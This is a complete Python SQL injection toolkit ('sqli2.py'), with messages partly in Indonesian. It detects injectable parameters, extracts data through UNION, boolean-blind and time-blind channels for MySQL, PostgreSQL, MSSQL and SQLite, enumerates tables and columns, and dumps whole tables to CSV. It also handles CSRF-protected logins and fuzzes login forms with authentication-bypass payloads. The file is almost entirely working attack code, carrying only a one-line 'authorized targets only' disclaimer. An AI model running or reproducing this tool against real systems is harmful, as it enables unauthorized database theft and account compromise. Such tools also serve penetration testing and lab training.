#!/usr/bin/env python3
"""
sqli2.py - advanced SQLi toolkit: session/CSRF aware, enumeration, CSV dump.

Modes:
  auth      log in with credentials + auto-handle CSRF token, save session
  detect    check for vulnerable parameters (error/boolean/time)
  columns   count columns (for UNION)
  union     extract a single query via UNION
  blind     extract a single query via boolean blind
  time      extract a single query via time blind
  fuzz      fuzz login bypass payloads
  tables    enumerate table names
  cols      enumerate column names of a table
  dump      dump a table to CSV (streaming, resumable)

Examples:
  python sqli2.py auth -u http://lab/login.php -f username -f password \
      --user admin --pass admin --success-sig Dashboard --save-session s.json

  python sqli2.py tables -u http://lab/item.php -p id --load-session s.json
  python sqli2.py cols   -u http://lab/item.php -p id -t users
  python sqli2.py dump   -u http://lab/item.php -p id -t users --limit 500 \
      -o out/users.csv --channel blind

For authorized targets only.
"""

import argparse
import csv
import hashlib
import html as htmlmod
import json
import os
import random
import re
import shutil
import statistics
import sys
import time

import requests

# ====================================================================== meta
VERSION = "2.0"

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}

ERROR_SIGS = [
    "you have an error in your sql syntax", "warning: mysql", "warning: mysqli",
    "unclosed quotation mark", "quoted string not properly terminated",
    "pg_query()", "pg_exec()", "sqlite3.operationalerror", "sqlite error",
    "ora-01756", "ora-00933", "microsoft ole db provider for sql server",
    "odbc sql server driver", "syntax error at or near", "division by zero",
]

TOKEN_HINTS = ("csrf", "token", "_token", "authenticity",
               "__requestverificationtoken", "nonce", "xsrf", "sid")

HIDDEN_INPUT = re.compile(r"<input\b[^>]*>", re.I)
INPUT_NAME = re.compile(r"""name\s*=\s*["']([^"']+)["']""", re.I)
INPUT_VALUE = re.compile(r"""value\s*=\s*["']([^"']*)["']""", re.I)
INPUT_TYPE = re.compile(r"""type\s*=\s*["']([^"']+)["']""", re.I)
META_TOKEN = re.compile(
    r"""<meta\b[^>]*name\s*=\s*["']([^"']+)["'][^>]*content\s*=\s*["']([^"']*)["']""",
    re.I)

MARK = "~~"
UNION_MARK = "~#~"
SEP = "||"

# ==================================================================== banner
BANNER_WIDE = r"""
███████╗ ██████╗ ██╗     ███╗   ███╗ █████╗ ██╗     ██╗███╗   ██╗ ██████╗ 
██╔════╝██╔═══██╗██║     ████╗ ████║██╔══██╗██║     ██║████╗  ██║██╔════╝ 
███████╗██║   ██║██║     ██╔████╔██║███████║██║     ██║██╔██╗ ██║██║  ███╗
╚════██║██║▄▄ ██║██║     ██║╚██╔╝██║██╔══██║██║     ██║██║╚██╗██║██║   ██║
███████║╚██████╔╝███████╗██║ ╚═╝ ██║██║  ██║███████╗██║██║ ╚████║╚██████╔╝
╚══════╝ ╚══▀▀═╝ ╚══════╝╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝╚═╝╚═╝  ╚═══╝ ╚═════╝ 

 ██████╗ ██╗   ██╗███╗   ██╗ ██████╗ ██╗   ██╗██╗  ██╗
██╔════╝ ██║   ██║████╗  ██║██╔════╝ ██║   ██║██║ ██╔╝
██║      ██║   ██║██╔██╗ ██║██║  ███╗██║   ██║█████╔╝ 
██║      ██║   ██║██║╚██╗██║██║   ██║██║   ██║██╔═██╗ 
╚██████╗ ╚██████╔╝██║ ╚████║╚██████╔╝╚██████╔╝██║  ██╗
 ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═╝
"""

BANNER_SLIM = r"""
╔═╗═╗ ╦╔╦╗╔═╗╦  ╦╔╗╔╔═╗
╚═╗╔╝ ║║║║╠═╣║  ║║║║║ ╦
╚═╝╚═╝╩╩ ╩╩ ╩╩═╝╩╝╚╝╚═╝
"""


def banner(force=False, quiet=False):
    if quiet:
        return
    wide = force or shutil.get_terminal_size((80, 24)).columns >= 80
    art = BANNER_WIDE if wide else BANNER_SLIM
    tail = f"  v{VERSION} - sql injection toolkit\n"
    if sys.stdout.isatty():
        print(f"\033[1;92m{art}\033[0m\033[1;90m{tail}\033[0m", end="", flush=True)
    else:
        print(art + tail, end="", flush=True)


# ====================================================================== target
class Target:
    def __init__(self, a):
        self.a = a
        self.s = requests.Session()
        self.s.headers.update(HEADERS)
        if a.cookie:
            self.s.headers["Cookie"] = a.cookie
        for h in (a.header or []):
            if ":" in h:
                k, v = h.split(":", 1)
                self.s.headers[k.strip()] = v.strip()
        if a.proxy:
            self.s.proxies = {"http": a.proxy, "https": a.proxy}
        if not a.verify:
            self.s.verify = False
            requests.packages.urllib3.disable_warnings()
        self.delay = a.delay
        self.timeout = a.timeout
        self.tokens = {}
        self.cols = a.cols
        self.prefix = a.prefix
        self.comment = a.comment
        self.extra = {}
        for kv in (getattr(a, "data", None) or []):
            if "=" in kv:
                k, v = kv.split("=", 1)
                self.extra[k] = v
        self._last = 0.0
        if a.load_session:
            self.load_session(a.load_session)

    # ---------------------------------------------------------------- session
    def save_session(self, path):
        data = {
            "cookies": requests.utils.dict_from_cookiejar(self.s.cookies),
            "tokens": self.tokens,
        }
        with open(path, "w") as f:
            json.dump(data, f, indent=2)
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass
        print(f"[+] Session disimpan: {path}")

    def load_session(self, path):
        if not os.path.exists(path):
            print(f"[!] File session gak ada: {path}")
            return
        with open(path) as f:
            data = json.load(f)
        self.s.cookies.update(data.get("cookies") or {})
        self.tokens = data.get("tokens") or {}
        print(f"[+] Session dimuat: {path} ({len(self.s.cookies)} cookie)")

    # -------------------------------------------------------------- transport
    def _sleep(self):
        if self.delay <= 0:
            return
        wait = self.delay + random.uniform(0, self.delay * 0.5)
        dt = time.time() - self._last
        if dt < wait:
            time.sleep(wait - dt)

    def _send(self, method, url, params=None, data=None, timeout=None, tries=3):
        timeout = timeout or self.timeout
        last = None
        for i in range(tries):
            self._sleep()
            try:
                r = self.s.request(method, url, params=params, data=data,
                                   timeout=timeout, allow_redirects=True)
                self._last = time.time()
                if r.status_code in (429, 502, 503, 504) and i < tries - 1:
                    time.sleep(2 ** i)
                    continue
                return r
            except requests.RequestException as e:
                last = e
                if i < tries - 1:
                    time.sleep(1.5 * (i + 1))
        raise last or RuntimeError("request gagal total")

    # ----------------------------------------------------------------- tokens
    @staticmethod
    def extract_hidden(html):
        found = {}
        for tag in HIDDEN_INPUT.findall(html):
            t = INPUT_TYPE.search(tag)
            if not t or t.group(1).lower() != "hidden":
                continue
            n = INPUT_NAME.search(tag)
            v = INPUT_VALUE.search(tag)
            if n:
                found[n.group(1)] = v.group(1) if v else ""
        for name, val in META_TOKEN.findall(html):
            if any(h in name.lower() for h in TOKEN_HINTS):
                found[name] = val
        return found

    @staticmethod
    def pick_tokens(hidden):
        return {k: v for k, v in hidden.items()
                if any(h in k.lower() for h in TOKEN_HINTS)}

    def refresh_tokens(self):
        url = self.a.token_url or self.a.url
        try:
            r = self._send("GET", url)
        except requests.RequestException:
            return
        fresh = self.pick_tokens(self.extract_hidden(r.text))
        if fresh:
            self.tokens.update(fresh)
            print(f"[*] Token di-refresh: {list(fresh)}")

    # ------------------------------------------------------------------ login
    def login(self):
        a = self.a
        print(f"[*] GET form login: {a.url}")
        r = self._send("GET", a.url)
        hidden = self.extract_hidden(r.text)
        self.tokens = self.pick_tokens(hidden)
        print(f"[+] Token CSRF: {list(self.tokens)}" if self.tokens
              else "[*] Tidak ada token, lanjut tanpa token.")

        data = dict(hidden)
        data.update(self.extra)
        data[a.user_field] = a.user
        data[a.pass_field] = a.pw
        data.setdefault("Login", "Login")

        print("[*] POST kredensial...")
        r2 = self._send("POST", a.url, data=data)
        low = r2.text.lower()

        if a.success_sig:
            ok = a.success_sig.lower() in low
        else:
            ok = (len(r2.history) > 0 or "logout" in low or "sign out" in low
                  or (a.pass_field.lower() not in low and len(r2.content) > 400))

        print(f"    status={r2.status_code} len={len(r2.content)} "
              f"redirects={len(r2.history)}")
        print("[+] Login berhasil." if ok else "[!] Login kemungkinan GAGAL.")
        if a.save_session:
            self.save_session(a.save_session)
        return ok

    # --------------------------------------------------------------- injector
    def inject(self, param, payload, extra=None, method=None):
        method = (method or self.a.method).upper()
        merged = dict(self.extra)
        if extra:
            merged.update(extra)
        params = dict(merged) if method == "GET" else None
        data = dict(merged) if method == "POST" else None
        box = params if method == "GET" else data
        box[param] = payload
        if self.tokens:
            if self.a.token_refresh:
                self.refresh_tokens()
            for k, v in self.tokens.items():
                box.setdefault(k, v)
        return self._send(method, self.a.url, params=params, data=data)


def fingerprint(r):
    body = r.content or b""
    return (r.status_code, len(body), hashlib.md5(body[:4000]).hexdigest())


def has_error(r):
    low = r.text.lower()
    return any(s in low for s in ERROR_SIGS)


# ================================================================ sql context
def _probe_context(t, param, comment=None, base_err=None):
    comments = []
    for c in (comment, t.comment, "-- -", "#", "--"):
        if c is not None and c not in comments:
            comments.append(c)
    if t.prefix is not None:
        prefixes = [t.prefix]
    else:
        prefixes = ["'", '"', "", "')", '"))']
    if base_err is None:
        try:
            base_err = has_error(t.inject(param, "1"))
        except requests.RequestException:
            base_err = False
    for pre in prefixes:
        for c in comments:
            try:
                rt = t.inject(param, f"1{pre} AND 1=1{c}")
                rf = t.inject(param, f"1{pre} AND 1=2{c}")
            except requests.RequestException:
                continue
            if has_error(rt) != base_err:
                continue
            if fingerprint(rt) != fingerprint(rf):
                return pre, c
    return None


def ensure_context(t, param, comment=None):
    if t.prefix is not None:
        return t.prefix, comment or t.comment
    found = _probe_context(t, param, comment)
    if found:
        t.prefix, t.comment = found
        print(f"[*] Injection context: prefix={t.prefix!r} "
              f"comment={t.comment!r}")
        return t.prefix, t.comment
    t.prefix = "'"
    if comment:
        t.comment = comment
    return t.prefix, t.comment


# ================================================================== detection
def detect(t, param):
    print("[*] Baseline...")
    base = t.inject(param, "1")
    b_fp, b_err = fingerprint(base), has_error(base)
    print(f"    status={base.status_code} len={len(base.content)} err={b_err}")

    print("[*] Error based...")
    hit = False
    error_prefix = None
    for p in ["'", '"', "\\", "')", "'))", "' AND 1=1"]:
        r = t.inject(param, "1" + p)
        if has_error(r) and not b_err:
            print(f"[+] RENTAN (error based): 1{p}")
            hit = True
            if p in ("'", '"', "')", "'))"):
                error_prefix = p
            break
    if not hit:
        print("[-] Tidak ada signature error baru.")

    print("[*] Boolean based...")
    found = _probe_context(t, param, t.comment, b_err)
    if found:
        t.prefix, t.comment = found
        print(f"[+] RENTAN (boolean based), prefix={t.prefix!r} "
              f"komentar={t.comment!r}")
        print(f"    TRUE=1{t.prefix} AND 1=1{t.comment}")
        hit = True
    else:
        if t.prefix is None and error_prefix:
            t.prefix = error_prefix
        print("[-] Boolean: tidak konsisten.")

    print("[*] Time based...")
    samples = []
    for _ in range(3):
        t0 = time.time()
        try:
            t.inject(param, "1")
        except requests.RequestException:
            pass
        samples.append(time.time() - t0)
    avg = statistics.mean(samples)
    print(f"    baseline rata-rata {avg:.2f}s")
    if t.prefix is not None:
        prefixes = [t.prefix]
    else:
        prefixes = ["'", '"', ""]
    comment = t.comment
    for db, body in (("mysql", "AND SLEEP(4)"),
                     ("postgres", "AND (SELECT 1 FROM pg_sleep(4))"),
                     ("mssql", ";WAITFOR DELAY '0:0:4'")):
        for pre in prefixes:
            pay = f"1{pre}{' ' if not body.startswith(';') else ''}{body}{comment}"
            t0 = time.time()
            try:
                t.inject(param, pay)
            except requests.RequestException:
                continue
            dt = time.time() - t0
            if dt > avg + 3.0:
                print(f"[+] RENTAN (time based) dbms~{db}: {dt:.2f}s")
                return


def find_columns(t, param, max_cols=20):
    print("[*] ORDER BY probing...")
    prefix, comment = ensure_context(t, param, t.comment)
    last = 0
    for n in range(1, max_cols + 1):
        ok = False
        r = t.inject(param, f"1{prefix} ORDER BY {n}{comment}")
        if r.status_code == 200 and not has_error(r):
            ok = True
        print(f"    ORDER BY {n}: {'OK' if ok else 'ERR'}")
        if ok:
            last = n
        elif last:
            break
    if last:
        print(f"[+] Kolom terdeteksi: {last}")
    return last


# ================================================================== ekstraksi
def union_scalar(t, param, query, cols, comment="-- -", db="mysql"):
    prefix, comment = ensure_context(t, param, comment)
    if db == "mysql":
        wrapped = f"CONCAT(0x7e237e,IFNULL(({query}),''),0x7e237e)"
    elif db == "mssql":
        wrapped = (f"'~#~'+COALESCE(CAST(({query}) AS NVARCHAR(MAX)),'')"
                   f"+'~#~'")
    else:
        wrapped = f"'~#~'||COALESCE(CAST(({query}) AS TEXT),'')||'~#~'"
    pattern = re.escape(UNION_MARK) + r"(.*?)" + re.escape(UNION_MARK)
    for idx in range(cols):
        f = ["NULL"] * cols
        f[idx] = wrapped
        payload = f"0{prefix} UNION SELECT " + ",".join(f) + comment
        r = t.inject(param, payload)
        m = re.search(pattern, r.text, re.S)
        if m:
            return htmlmod.unescape(m.group(1))
    return None


def _bool_baselines(t, param, comment):
    prefix = t.prefix or ""
    rt = t.inject(param, f"1{prefix} AND 1=1{comment}")
    rf = t.inject(param, f"1{prefix} AND 1=2{comment}")
    return fingerprint(rt), fingerprint(rf)


def _bool_cond(t, param, expr, comment, tries=2,
               true_fp=None, false_fp=None):
    prefix = t.prefix or ""
    if true_fp is None or false_fp is None:
        true_fp, false_fp = _bool_baselines(t, param, comment)
    for _ in range(tries):
        try:
            r = t.inject(param, f"1{prefix} AND ({expr}){comment}")
        except requests.RequestException:
            continue
        fp = fingerprint(r)
        if fp == true_fp:
            return True
        if fp == false_fp:
            return False
    return False


def _bisect(expr_fn, lo, hi, cond, tries=2):
    while lo < hi:
        mid = (lo + hi) // 2
        ok = False
        for _ in range(tries):
            if cond(expr_fn(mid)):
                ok = True
                break
        if ok:
            lo = mid + 1
        else:
            hi = mid
    return lo


def _sql_funcs(db):
    length = {"mysql": "LENGTH", "postgres": "LENGTH",
              "sqlite": "LENGTH", "mssql": "LEN"}[db]
    code = {"mysql": "ASCII", "postgres": "ASCII",
            "sqlite": "UNICODE", "mssql": "ASCII"}[db]
    sub = {"mysql": "SUBSTRING", "postgres": "SUBSTRING",
           "sqlite": "SUBSTR", "mssql": "SUBSTRING"}[db]
    return length, code, sub


def blind_string(t, param, query, db, comment, max_len=500):
    prefix, comment = ensure_context(t, param, comment)
    length_fn, code_fn, sub_fn = _sql_funcs(db)
    true_fp, false_fp = _bool_baselines(t, param, comment)
    if true_fp == false_fp:
        raise SystemExit("[!] Boolean baseline TRUE/FALSE sama; cek prefix/"
                         "comment atau pakai channel lain.")
    cond = lambda e: _bool_cond(t, param, e, comment,
                                true_fp=true_fp, false_fp=false_fp)

    n = _bisect(lambda m: f"{length_fn}(({query}))>{m}", 0, 10000, cond)
    if n == 0:
        return ""
    n = min(n, max_len)
    out = []
    for pos in range(1, n + 1):
        code = _bisect(lambda m: f"{code_fn}({sub_fn}(({query}),{pos},1))>{m}",
                       31, 127, cond)
        out.append(chr(code))
        print(f"\r    [{pos:>3}/{n}] {''.join(out)}", end="", flush=True)
    print()
    return "".join(out)


def time_string(t, param, query, db, comment, delay=3, max_len=500):
    prefix, comment = ensure_context(t, param, comment)
    if db == "sqlite":
        raise SystemExit("[!] Time channel tidak didukung untuk sqlite; "
                         "gunakan --channel blind.")
    length_fn, code_fn, sub_fn = _sql_funcs(db)
    samples = []
    for _ in range(3):
        t0 = time.time()
        t.inject(param, "1")
        samples.append(time.time() - t0)
    thresh = statistics.mean(samples) + delay * 0.65
    print(f"[*] threshold waktu {thresh:.2f}s")

    def cond(expr):
        if db == "mysql":
            pay = f"1{prefix} AND IF(({expr}),SLEEP({delay}),0){comment}"
        elif db == "postgres":
            pay = (f"1{prefix} AND (SELECT 1 FROM pg_sleep({delay}) "
                   f"WHERE ({expr})) IS NOT NULL{comment}")
        elif db == "mssql":
            pay = f"1{prefix};IF ({expr}) WAITFOR DELAY '0:0:{delay}'{comment}"
        else:
            return False
        t0 = time.time()
        try:
            t.inject(param, pay)
        except requests.RequestException:
            return False
        return (time.time() - t0) > thresh

    n = _bisect(lambda m: f"{length_fn}(({query}))>{m}", 0, 10000,
                cond, tries=1)
    if n == 0:
        return ""
    n = min(n, max_len)
    out = []
    for pos in range(1, n + 1):
        code = _bisect(lambda m: f"{code_fn}({sub_fn}(({query}),{pos},1))>{m}",
                       31, 127, cond, tries=1)
        out.append(chr(code))
        print(f"\r    [{pos:>3}/{n}] {''.join(out)}", end="", flush=True)
    print()
    return "".join(out)


def scalar(t, param, query, channel, db, comment):
    if channel == "union":
        if not t.cols:
            t.cols = find_columns(t, param)
        if not t.cols:
            raise SystemExit("[!] UNION gagal, gak nemu kolom.")
        return union_scalar(t, param, query, t.cols, comment, db) or ""
    if channel == "blind":
        return blind_string(t, param, query, db, comment)
    return time_string(t, param, query, db, comment)


# ================================================================== enumerasi
def q_tables(db):
    return {
        "mysql": "SELECT GROUP_CONCAT(table_name SEPARATOR 0x7c7c) "
                 "FROM information_schema.tables WHERE table_schema=database()",
        "postgres": "SELECT STRING_AGG(table_name,'||') "
                    "FROM information_schema.tables WHERE table_schema='public'",
        "mssql": "SELECT STRING_AGG(table_name,'||') "
                 "FROM information_schema.tables WHERE table_catalog=DB_NAME()",
        "sqlite": "SELECT GROUP_CONCAT(name,'||') FROM sqlite_master "
                  "WHERE type='table'",
    }[db]


def q_columns(table, db):
    h = "0x" + table.encode().hex()
    safe = table.replace("'", "''")
    return {
        "mysql": f"SELECT GROUP_CONCAT(column_name SEPARATOR 0x7c7c) "
                 f"FROM information_schema.columns WHERE table_schema=database() "
                 f"AND table_name={h}",
        "postgres": f"SELECT STRING_AGG(column_name,'||') "
                    f"FROM information_schema.columns "
                    f"WHERE table_schema='public' AND table_name='{safe}'",
        "mssql": f"SELECT STRING_AGG(column_name,'||') "
                 f"FROM information_schema.columns "
                 f"WHERE table_catalog=DB_NAME() AND table_name='{safe}'",
        "sqlite": f"SELECT GROUP_CONCAT(name,'||') FROM pragma_table_info('{safe}')",
    }[db]


def do_tables(t, param, channel, db, comment):
    raw = scalar(t, param, q_tables(db), channel, db, comment)
    items = [x for x in raw.split(SEP) if x]
    print(f"[+] {len(items)} tabel:")
    for i in items:
        print(f"    - {i}")
    return items


def do_cols(t, param, table, channel, db, comment):
    raw = scalar(t, param, q_columns(table, db), channel, db, comment)
    items = [x for x in raw.split(SEP) if x]
    print(f"[+] {len(items)} kolom di '{table}':")
    for i in items:
        print(f"    - {i}")
    return items


# ======================================================================= dump
def concat_expr(cols, db):
    if db == "mysql":
        inner = ",".join(f"IFNULL(CAST(`{c}` AS CHAR),0x4e554c4c)" for c in cols)
        return f"CONCAT(0x7e7e,CONCAT_WS(0x7c7c,{inner}),0x7e7e)"
    if db == "mssql":
        inner = ",".join(f"ISNULL(CAST([{c}] AS NVARCHAR(MAX)),'')" for c in cols)
        return f"'~~'+CONCAT_WS('||',{inner})+'~~'"
    if db == "postgres":
        inner = ",".join(f"COALESCE(CAST(\"{c}\" AS TEXT),'')" for c in cols)
        return f"'~~'||CONCAT_WS('||',{inner})||'~~'"
    inner = "||'||'||".join(f"IFNULL({c},'')" for c in cols)
    return f"'~~'||{inner}||'~~'"


def dump(t, param, table, cols, channel, db, comment, out_path, limit, offset):
    parent = os.path.dirname(out_path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    fresh = not (os.path.exists(out_path) and os.path.getsize(out_path) > 0)

    fh = open(out_path, "a", newline="", encoding="utf-8-sig")
    w = csv.writer(fh, quoting=csv.QUOTE_ALL)
    if fresh:
        w.writerow(cols)

    expr = concat_expr(cols, db)
    got = 0
    try:
        while got < limit:
            if db == "mssql":
                q = (f"SELECT {expr} FROM {table} ORDER BY (SELECT NULL) "
                     f"OFFSET {offset} ROWS FETCH NEXT 1 ROWS ONLY")
            else:
                q = f"SELECT {expr} FROM {table} LIMIT 1 OFFSET {offset}"
            row = scalar(t, param, q, channel, db, comment)
            if not row:
                break
            if row.startswith(MARK) and row.endswith(MARK):
                row = row[len(MARK):-len(MARK)]
            parts = row.split(SEP)
            if len(parts) < len(cols):
                parts += [""] * (len(cols) - len(parts))
            w.writerow(parts[:len(cols)])
            fh.flush()
            got += 1
            offset += 1
            print(f"\r[+] {got} baris (offset {offset})", end="", flush=True)
    except KeyboardInterrupt:
        print("\n[!] Dihentikan, data tersimpan tetap aman.")
    finally:
        fh.close()
    print(f"\n[+] Selesai. {got} baris -> {out_path}")
    print(f"[*] Resume: --offset {offset}")


# ======================================================================= fuzz
LOGIN_PAYLOADS = [
    "' OR '1'='1' -- -", "' OR '1'='1'#", "' OR '1'='1'/*",
    "admin' -- -", "admin'#", "admin'/*", "' OR 1=1 -- -", "' OR 1=1#",
    "' OR 'x'='x", "') OR ('1'='1' -- -", "admin' OR '1'='1' -- -",
    "\" OR \"\"=\"", "admin\"-- -", "' UNION SELECT 1,1,1 -- -",
    "admin' OR 1=1 LIMIT 1 -- -", "' OR SLEEP(3) -- -",
]


def fuzz_login(t, fields):
    if not t.tokens:
        try:
            r = t._send("GET", t.a.url)
            t.tokens = t.pick_tokens(t.extract_hidden(r.text))
            if t.tokens:
                print(f"[*] Token ditemukan: {list(t.tokens)}")
        except requests.RequestException:
            pass
    base = dict(t.extra)
    base.update({f: "admin" for f in fields})
    for p in LOGIN_PAYLOADS:
        if t.a.token_refresh:
            t.refresh_tokens()
        data = dict(base)
        data.update(t.tokens)
        for f in fields:
            data[f] = p
        try:
            if t.a.method.upper() == "POST":
                r = t._send("POST", t.a.url, data=data)
            else:
                r = t._send("GET", t.a.url, params=data)
        except requests.RequestException as e:
            print(f"  [!] {p} -> {e}")
            continue
        low = r.text.lower()
        hit = (len(r.history) > 0 or "logout" in low or "dashboard" in low
               or ("invalid" not in low and "salah" not in low
                   and len(r.content) > 500))
        print(f"  [{'HIT ' if hit else '    '}] {p} -> "
              f"{r.status_code} len={len(r.content)}")


# ======================================================================= main
EPILOG = r"""
MODES:
  auth      log in + handle CSRF, save session
  detect    check for vulnerable parameters (error/boolean/time)
  columns   count columns for UNION
  union     extract a single query via UNION
  blind     extract a single query via boolean blind
  time      extract a single query via time blind
  fuzz      fuzz login bypass payloads
  tables    enumerate table names
  cols      enumerate column names of a table
  dump      dump table to CSV (streaming, resumable)

EXAMPLES:
  sqli2.py auth -u http://lab/login.php --user-field user --pass-field pass \
      --user a --pass b --save-session s.json
  sqli2.py detect -u http://lab/item.php -p id
  sqli2.py tables -u http://lab/item.php -p id --load-session s.json
  sqli2.py dump -u http://lab/item.php -p id -t users -o out.csv
"""


class _Parser(argparse.ArgumentParser):
    def error(self, message):
        self.print_usage(sys.stderr)
        self.exit(2, f"{self.prog}: error: {message}\n"
                     f"       try '{self.prog} --help' for the list of options.\n")


def build_parser():
    ap = _Parser(
        prog="sqli2.py",
        usage="%(prog)s <mode> -u URL [options]\n       %(prog)s --help",
        description="Advanced SQLi toolkit for labs / authorized targets. "
                    "Detect first, then extract.",
        epilog=EPILOG,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("mode", metavar="MODE",
                    choices=["auth", "detect", "columns", "union", "blind",
                             "time", "fuzz", "tables", "cols", "dump"],
                    help="operation mode (see MODES below)")

    g = ap.add_argument_group("target & connection")
    g.add_argument("-u", "--url", metavar="URL", required=True,
                   help="target URL")
    g.add_argument("-m", "--method", metavar="METHOD", default="GET",
                   choices=["GET", "POST"], help="HTTP method (default: GET)")
    g.add_argument("-d", "--data", metavar="K=V", action="append", default=[],
                   help="extra key=val pair (repeatable)")
    g.add_argument("--cookie", metavar="COOKIE", help="raw Cookie header")
    g.add_argument("--header", metavar="'K: V'", action="append", default=[],
                   help="extra header (repeatable)")
    g.add_argument("--proxy", metavar="URL", help="HTTP(S) proxy")
    g.add_argument("--no-verify", dest="verify", action="store_false",
                   help="disable TLS verification")
    g.add_argument("--delay", metavar="SEC", type=float, default=0.0,
                   help="delay between requests (default: 0)")
    g.add_argument("--timeout", metavar="SEC", type=float, default=25,
                   help="request timeout (default: 25)")

    g = ap.add_argument_group("auth & session")
    g.add_argument("-f", "--field", metavar="FIELD", action="append", default=[],
                   help="login form field (repeatable)")
    g.add_argument("--user-field", metavar="FIELD", default="username",
                   help="username field name (default: username)")
    g.add_argument("--pass-field", metavar="FIELD", default="password",
                   help="password field name (default: password)")
    g.add_argument("--user", metavar="USER", help="username credential")
    g.add_argument("--pass", dest="pw", metavar="PASS", help="password credential")
    g.add_argument("--success-sig", metavar="STR",
                   help="string that marks a successful login")
    g.add_argument("--save-session", metavar="FILE",
                   help="save cookies/tokens to a JSON file")
    g.add_argument("--load-session", metavar="FILE",
                   help="load cookies/tokens from a JSON file")
    g.add_argument("--token-url", metavar="URL",
                   help="URL to refresh tokens from (default: target URL)")
    g.add_argument("--token-refresh", action="store_true",
                   help="refresh token on every request")

    g = ap.add_argument_group("injection")
    g.add_argument("-p", "--param", metavar="PARAM",
                   help="parameter to inject")
    g.add_argument("--db", metavar="DB", default="mysql",
                   choices=["mysql", "postgres", "mssql", "sqlite"],
                   help="target DBMS (default: mysql)")
    g.add_argument("--comment", metavar="STR", default="-- -",
                   help="SQL closing comment (default: '-- -')")
    g.add_argument("-P", "--prefix", metavar="STR", default=None,
                   help="SQL breakout prefix after numeric seed, e.g. \"'\" "
                        "(default: auto-detect)")
    g.add_argument("--channel", metavar="CHANNEL", default="blind",
                   choices=["union", "blind", "time"],
                   help="extraction channel (default: blind)")
    g.add_argument("-c", "--cols", metavar="N", type=int,
                   help="column count (skip probing)")

    g = ap.add_argument_group("extraction & output")
    g.add_argument("-t", "--table", metavar="TABLE", help="target table name")
    g.add_argument("-C", "--column", metavar="COL", action="append", default=[],
                   help="column name to dump (repeatable)")
    g.add_argument("-q", "--query", metavar="SQL", default="SELECT version()",
                   help="scalar query (default: SELECT version())")
    g.add_argument("--limit", metavar="N", type=int, default=200,
                   help="max dump rows (default: 200)")
    g.add_argument("--offset", metavar="N", type=int, default=0,
                   help="starting dump offset (default: 0)")
    g.add_argument("-o", "--out", metavar="FILE",
                   help="CSV output path (default: dump_<table>.csv)")

    g = ap.add_argument_group("misc")
    g.add_argument("--no-banner", action="store_true", help="hide the banner")
    g.add_argument("--version", action="version",
                   version=f"%(prog)s {VERSION}", help="show version")
    return ap


def main():
    ap = build_parser()
    banner(quiet=("--no-banner" in sys.argv[1:]))
    a = ap.parse_args()

    needs_param = a.mode not in ("auth", "fuzz")
    if needs_param and not a.param:
        ap.error("this mode requires -p")
    if a.mode == "auth" and not (a.user and a.pw):
        ap.error("auth requires --user and --pass")
    if a.mode == "fuzz" and not a.field:
        ap.error("fuzz requires at least one -f")
    if a.mode in ("cols", "dump") and not a.table:
        ap.error("this mode requires -t")

    t = Target(a)

    if a.mode == "auth":
        t.login()
    elif a.mode == "detect":
        detect(t, a.param)
    elif a.mode == "columns":
        find_columns(t, a.param)
    elif a.mode == "union":
        cols = a.cols or find_columns(t, a.param)
        print(union_scalar(t, a.param, a.query, cols, a.comment,
                           a.db) or "[!] kosong")
    elif a.mode == "blind":
        print(blind_string(t, a.param, a.query, a.db, a.comment))
    elif a.mode == "time":
        print(time_string(t, a.param, a.query, a.db, a.comment))
    elif a.mode == "fuzz":
        fuzz_login(t, a.field)
    elif a.mode == "tables":
        do_tables(t, a.param, a.channel, a.db, a.comment)
    elif a.mode == "cols":
        do_cols(t, a.param, a.table, a.channel, a.db, a.comment)
    elif a.mode == "dump":
        cols = a.column or do_cols(t, a.param, a.table, a.channel, a.db, a.comment)
        out = a.out or f"dump_{a.table}.csv"
        print(f"[*] Dump {len(cols)} kolom dari '{a.table}' -> {out} "
              f"(channel={a.channel})")
        dump(t, a.param, a.table, cols, a.channel, a.db, a.comment,
             out, a.limit, a.offset)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Batal.")
        sys.exit(1)
    except requests.RequestException as e:
        print(f"\n[!] Error jaringan: {e}")
        sys.exit(2)
